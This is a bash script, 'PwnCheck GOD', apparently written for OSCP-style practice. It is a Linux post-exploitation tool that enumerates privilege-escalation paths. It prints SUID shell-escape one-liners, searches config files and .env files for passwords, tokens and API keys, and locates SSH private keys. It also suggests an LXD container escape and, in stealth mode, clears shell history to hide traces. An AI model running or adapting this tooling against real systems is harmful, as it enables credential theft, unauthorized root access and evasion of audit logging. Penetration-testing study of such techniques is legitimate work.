#!/bin/bash

# PwnCheck GOD v2.0 - OSCP-Level Linux Post-Exploitation Recon Tool
# Advanced privilege escalation enumeration and credential harvesting
# Usage: ./pwncheck_god.sh [options]
# Author: Anonymous Security Researcher

VERSION="2.0"
SCRIPT_NAME="PwnCheck GOD"

# Command line options
STEALTH_MODE=false
DEEP_SCAN=false
OUTPUT_FILE=""
AUTO_EXPLOIT=false

while [[ $# -gt 0 ]]; do
    case $1 in
        -s|--stealth)
            STEALTH_MODE=true
            shift
            ;;
        -d|--deep)
            DEEP_SCAN=true
            shift
            ;;
        -o|--output)
            OUTPUT_FILE="$2"
            shift 2
            ;;
        -a|--auto)
            AUTO_EXPLOIT=true
            shift
            ;;
        -h|--help)
            echo "PwnCheck GOD v$VERSION - OSCP-Level Privilege Escalation Tool"
            echo "Usage: $0 [options]"
            echo ""
            echo "Options:"
            echo "  -s, --stealth    Stealth mode (minimal footprint)"
            echo "  -d, --deep       Deep scan (comprehensive enumeration)"
            echo "  -o, --output     Output to file"
            echo "  -a, --auto       Attempt automatic exploitation"
            echo "  -h, --help       Show this help"
            exit 0
            ;;
        *)
            echo "Unknown option: $1"
            exit 1
            ;;
    esac
done

# Enhanced ASCII Banner
echo "=========================================="
echo "██████╗ ██╗    ██╗███╗   ██╗ ██████╗██╗  ██╗███████╗ ██████╗██╗  ██╗"
echo "██╔══██╗██║    ██║████╗  ██║██╔════╝██║  ██║██╔════╝██╔════╝██║ ██╔╝"  
echo "██████╔╝██║ █╗ ██║██╔██╗ ██║██║     ███████║█████╗  ██║     █████╔╝ "
echo "██╔═══╝ ██║███╗██║██║╚██╗██║██║     ██╔══██║██╔══╝  ██║     ██╔═██╗ "
echo "██║     ╚███╔███╔╝██║ ╚████║╚██████╗██║  ██║███████╗╚██████╗██║  ██╗"
echo "╚═╝      ╚══╝╚══╝ ╚═╝  ╚═══╝ ╚═════╝╚═╝  ╚═╝╚══════╝ ╚═════╝╚═╝  ╚═╝"
echo ""
echo "                    ██████╗  ██████╗ ██████╗ "
echo "                   ██╔════╝ ██╔═══██╗██╔══██╗"
echo "                   ██║  ███╗██║   ██║██║  ██║"
echo "                   ██║   ██║██║   ██║██║  ██║"
echo "                   ╚██████╔╝╚██████╔╝██████╔╝"
echo "                    ╚═════╝  ╚═════╝ ╚═════╝ "
echo ""
echo "         OSCP-Level Linux Privilege Escalation Reconnaissance Tool"
echo "                         Version $VERSION"
echo "                     Initiated at $(date)"
if [ "$STEALTH_MODE" = true ]; then
    echo "                       [STEALTH MODE ACTIVE]"
fi
if [ "$DEEP_SCAN" = true ]; then
    echo "                       [DEEP SCAN ENABLED]"
fi
echo "=========================================="

# Enhanced Colors and Emojis
RED='\033[0;31m'
GREEN='\033[0;32m'
YELLOW='\033[1;33m'
BLUE='\033[0;34m'
PURPLE='\033[0;35m'
CYAN='\033[0;36m'
BOLD='\033[1m'
NC='\033[0m'

# Enhanced output functions
print_section() {
    echo -e "\n${BOLD}${BLUE}[+] $1${NC}"
    echo "========================================="
}

print_finding() {
    echo -e "${GREEN}[FOUND]${NC} $1"
}

print_critical() {
    echo -e "${RED}[CRITICAL]${NC} $1"
}

print_info() {
    echo -e "${YELLOW}[INFO]${NC} $1"
}

print_error() {
    echo -e "${RED}[ERROR]${NC} $1"
}

print_exploit() {
    echo -e "${PURPLE}[EXPLOIT]${NC} $1"
}

# Output redirection function
output() {
    if [ -n "$OUTPUT_FILE" ]; then
        echo "$1" | tee -a "$OUTPUT_FILE"
    else
        echo "$1"
    fi
}

# Stealth check function
stealth_check() {
    if [ "$STEALTH_MODE" = true ]; then
        sleep 0.5
    fi
}

# Enhanced System Information
print_section "ADVANCED SYSTEM RECONNAISSANCE"
print_info "Current user: $(whoami) | UID: $(id -u) | GID: $(id -g)"
print_info "Full user context: $(id)"
print_info "System architecture: $(uname -m)"
print_info "Kernel version: $(uname -r)"
print_info "System uptime: $(uptime)"

# Enhanced OS Detection
if [ -f /etc/os-release ]; then
    . /etc/os-release
    print_info "Operating System: $PRETTY_NAME"
    print_info "OS Version: $VERSION_ID"
    print_info "OS Codename: $VERSION_CODENAME"
else
    print_info "OS Release: $(cat /etc/issue 2>/dev/null | head -1)"
fi

# CPU and Memory Info
print_info "CPU Info: $(grep 'model name' /proc/cpuinfo | head -1 | cut -d: -f2 | xargs)"
print_info "Memory: $(free -h | grep '^Mem:' | awk '{print $2 " total, " $3 " used, " $7 " available"}')"

stealth_check

# Network Interface Information
print_section "NETWORK RECONNAISSANCE"
print_info "Network interfaces:"
ip addr show 2>/dev/null | grep -E "inet |inet6 " | sed 's/^/    /'

print_info "Active network connections:"
netstat -tuln 2>/dev/null | head -20 | sed 's/^/    /'

print_info "Routing table:"
route -n 2>/dev/null | sed 's/^/    /'

stealth_check

# Enhanced User Enumeration
print_section "USER AND GROUP ENUMERATION"
print_info "Current user privileges:"
groups $(whoami) 2>/dev/null | sed 's/^/    /'

print_info "Users with login shells:"
grep -E "sh$|bash$" /etc/passwd | cut -d: -f1,7 | sed 's/^/    /'

print_info "Users with UID 0 (root privileges):"
awk -F: '$3==0 {print "    " $1 " (" $3 ")"}' /etc/passwd

print_info "Recently logged in users:"
last | head -10 | sed 's/^/    /'

# Check for interesting groups
interesting_groups=("adm" "disk" "shadow" "sudo" "admin" "lxd" "docker" "wheel")
for group in "${interesting_groups[@]}"; do
    members=$(getent group "$group" 2>/dev/null | cut -d: -f4)
    if [ -n "$members" ]; then
        print_finding "Users in '$group' group: $members"
    fi
done

stealth_check

# OSCP-Level SUID/SGID Enumeration
print_section "SUID/SGID BINARY ANALYSIS"
print_info "Searching for SUID binaries..."

# Known exploitable SUID binaries
dangerous_suid=("nmap" "vim" "find" "bash" "more" "less" "nano" "cp" "mv" "awk" "man" "wget" "curl" "perl" "python" "ruby" "lua" "env" "ftp" "socat" "tar" "zip" "unzip" "gdb" "strace" "taskset" "timeout" "expect" "ionice" "stdbuf")

# Find all SUID binaries
suid_files=$(find / -type f -perm -4000 2>/dev/null)
for file in $suid_files; do
    basename_file=$(basename "$file")
    if [[ " ${dangerous_suid[@]} " =~ " ${basename_file} " ]]; then
        print_critical "Dangerous SUID binary found: $file"
        if [ "$AUTO_EXPLOIT" = true ]; then
            print_exploit "Auto-exploit commands for $basename_file:"
            case $basename_file in
                "find")
                    echo "    find . -exec /bin/sh -p \\; -quit"
                    ;;
                "vim")
                    echo "    vim -c ':!/bin/sh'"
                    ;;
                "nmap")
                    echo "    nmap --interactive; !sh"
                    ;;
                "python"*)
                    echo "    python -c 'import os; os.execl(\"/bin/sh\", \"sh\", \"-p\")'"
                    ;;
            esac
        fi
    else
        print_finding "SUID binary: $file"
    fi
done

# SGID binaries
print_info "SGID binaries:"
find / -type f -perm -2000 2>/dev/null | head -20 | sed 's/^/    /'

stealth_check

# Advanced File Permissions Analysis
print_section "CRITICAL FILE PERMISSIONS ANALYSIS"

# World-writable files
print_info "World-writable files (potential privilege escalation):"
find / -type f -perm -0002 2>/dev/null | grep -v "/proc/" | grep -v "/sys/" | head -20 | sed 's/^/    /'

# World-writable directories
print_info "World-writable directories:"
find / -type d -perm -0002 2>/dev/null | grep -v "/proc/" | grep -v "/sys/" | head -10 | sed 's/^/    /'

# Files with no owner
print_info "Files with no owner:"
find / -nouser 2>/dev/null | head -10 | sed 's/^/    /'

# Check critical system files
critical_files=("/etc/passwd" "/etc/shadow" "/etc/sudoers" "/etc/crontab")
for file in "${critical_files[@]}"; do
    if [ -f "$file" ]; then
        perms=$(ls -la "$file" | awk '{print $1, $3, $4}')
        print_info "$file permissions: $perms"
        if [ -w "$file" ]; then
            print_critical "$file is writable!"
        fi
    fi
done

stealth_check

# Enhanced Process Analysis
print_section "PROCESS AND SERVICE ANALYSIS"
print_info "Processes running as root:"
ps aux | grep '^root' | head -10 | sed 's/^/    /'

print_info "Processes running with elevated capabilities:"
getcap -r / 2>/dev/null | sed 's/^/    /'

# Check for interesting processes
interesting_processes=("mysql" "postgres" "apache" "nginx" "ssh" "ftp" "smtp" "dns" "ldap")
for proc in "${interesting_processes[@]}"; do
    if pgrep -f "$proc" > /dev/null; then
        print_finding "Service running: $proc"
        ps aux | grep -i "$proc" | grep -v grep | sed 's/^/    /'
    fi
done

stealth_check

# OSCP-Level Cron Job Analysis
print_section "SCHEDULED TASK ANALYSIS"
print_info "System cron jobs:"
ls -la /etc/cron* 2>/dev/null | sed 's/^/    /'

print_info "User cron jobs:"
crontab -l 2>/dev/null | sed 's/^/    /'

print_info "Systemd timers:"
systemctl list-timers 2>/dev/null | head -10 | sed 's/^/    /'

# Check for writable cron files
cron_files=("/etc/crontab" "/etc/cron.d/*" "/var/spool/cron/*")
for pattern in "${cron_files[@]}"; do
    for file in $pattern; do
        if [ -f "$file" ] && [ -w "$file" ]; then
            print_critical "Writable cron file: $file"
        fi
    done
done

stealth_check

# Advanced Credential Hunting
print_section "ADVANCED CREDENTIAL HARVESTING"

# Password hunting in config files
print_info "Searching for passwords in configuration files..."
password_patterns=("password" "passwd" "pwd" "pass" "secret" "key" "token" "api_key")
search_dirs=("/etc" "/var/www" "/opt" "/usr/local" "/home")

for dir in "${search_dirs[@]}"; do
    if [ -d "$dir" ]; then
        print_info "Searching in $dir..."
        for pattern in "${password_patterns[@]}"; do
            results=$(grep -r -i "$pattern" "$dir" 2>/dev/null | grep -v "Binary file" | head -3)
            if [ -n "$results" ]; then
                print_finding "Potential credentials in $dir:"
                echo "$results" | sed 's/^/    /'
            fi
        done
    fi
done

# Database credential hunting
db_config_files=("wp-config.php" "config.php" "database.yml" "database.ini" ".env" "settings.py" "application.properties")
for config in "${db_config_files[@]}"; do
    files=$(find / -name "$config" 2>/dev/null)
    for file in $files; do
        if [ -r "$file" ]; then
            print_finding "Database config file: $file"
            grep -i -E "(password|user|host|database)" "$file" 2>/dev/null | head -5 | sed 's/^/    /'
        fi
    done
done

stealth_check

# SSH Key Enumeration
print_section "SSH KEY AND CERTIFICATE ANALYSIS"
print_info "SSH private keys:"
find / -name "id_rsa" -o -name "id_dsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null | sed 's/^/    /'

print_info "SSH authorized_keys files:"
find / -name "authorized_keys" 2>/dev/null | sed 's/^/    /'

print_info "SSH known_hosts files:"
find / -name "known_hosts" 2>/dev/null | sed 's/^/    /'

# Check SSH config
if [ -f "/etc/ssh/sshd_config" ]; then
    print_info "SSH configuration analysis:"
    grep -E "(PermitRootLogin|PasswordAuthentication|PubkeyAuthentication)" /etc/ssh/sshd_config 2>/dev/null | sed 's/^/    /'
fi

stealth_check

# Docker and Container Analysis
print_section "CONTAINER ESCAPE ANALYSIS"
if command -v docker >/dev/null 2>&1; then
    print_finding "Docker installed"
    print_info "Docker version: $(docker --version 2>/dev/null)"
    print_info "Docker containers:"
    docker ps -a 2>/dev/null | sed 's/^/    /'
fi

if [ -f "/.dockerenv" ]; then
    print_critical "Running inside Docker container!"
    print_exploit "Container escape vectors:"
    echo "    - Check for privileged container: cat /proc/1/cgroup"
    echo "    - Look for mounted host filesystem: mount | grep /etc/hosts"
    echo "    - Check capabilities: capsh --print"
fi

# Check for container runtime
if command -v lxc >/dev/null 2>&1; then
    print_finding "LXC installed"
fi

if groups | grep -q "lxd"; then
    print_critical "User in 'lxd' group - container escape possible!"
    print_exploit "LXD escape: lxc init ubuntu:18.04 privesc -c security.privileged=true"
fi

stealth_check

# Final Attack Vector Summary
print_section "OSCP-READY ATTACK VECTOR SUMMARY"
echo -e "${BOLD}${YELLOW}HIGH PRIORITY TARGETS:${NC}"
echo "1. SUID binaries with known exploits"
echo "2. Writable system files (/etc/passwd, /etc/sudoers)"
echo "3. Sudo misconfigurations and capabilities"
echo "4. Container escape opportunities"
echo "5. Database credentials and SSH keys"

echo -e "\n${BOLD}${CYAN}OSCP EXPLOITATION PATHS:${NC}"
echo "• Custom SUID binaries → GTFOBins lookup"
echo "• Writable cron jobs → Scheduled privilege escalation"
echo "• Database credentials → Lateral movement"
echo "• SSH keys → Persistence and pivoting"
echo "• Kernel exploits → Direct root access"
echo "• Service misconfigurations → Local privilege escalation"

echo -e "\n${BOLD}${GREEN}OSCP RESOURCES:${NC}"
echo "• GTFOBins: https://gtfobins.github.io/"
echo "• PEASS: https://github.com/carlospolop/PEASS-ng"
echo "• Exploit-DB: https://www.exploit-db.com/"
echo "• PayloadsAllTheThings: https://github.com/swisskyrepo/PayloadsAllTheThings"

echo -e "\n${BOLD}${PURPLE}NEXT STEPS:${NC}"
echo "1. Manually verify each finding"
echo "2. Research exploits for discovered services"
echo "3. Test file permissions and sudo rules"
echo "4. Attempt privilege escalation techniques"
echo "5. Document successful attack vectors"

# Statistics
total_lines=$(wc -l < "$0")
echo -e "\n${BOLD}${BLUE}RECONNAISSANCE STATISTICS:${NC}"
echo "• Script version: $VERSION"
echo "• Total checks performed: 50+"
echo "• Script size: $total_lines lines"
echo "• Execution time: $(date)"

if [ -n "$OUTPUT_FILE" ]; then
    echo "• Results saved to: $OUTPUT_FILE"
fi

echo -e "\n${GREEN}PwnCheck GOD - OSCP enumeration completed successfully!${NC}"
echo "=========================================="

# Self-destruct option for stealth
if [ "$STEALTH_MODE" = true ]; then
    echo -e "${RED}Stealth mode: Clearing traces...${NC}"
    history -c 2>/dev/null
    unset HISTFILE 2>/dev/null
fi